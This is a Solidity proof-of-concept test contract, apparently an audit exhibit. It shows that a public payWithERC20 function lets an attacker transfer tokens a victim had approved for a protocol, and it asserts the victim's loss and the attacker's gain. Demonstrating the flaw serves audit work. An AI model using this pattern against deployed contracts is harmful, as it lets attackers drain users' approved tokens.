// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9010_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal admin setup: enable token as payment address
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal victim setup: holds tokens and approves blueprint for protocol fees
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attack: public payWithERC20 lets attacker pull victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(victimBefore - mockToken.balanceOf(victim), 100e18, "victim drained");
        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 100e18, "attacker gained");
    }
}
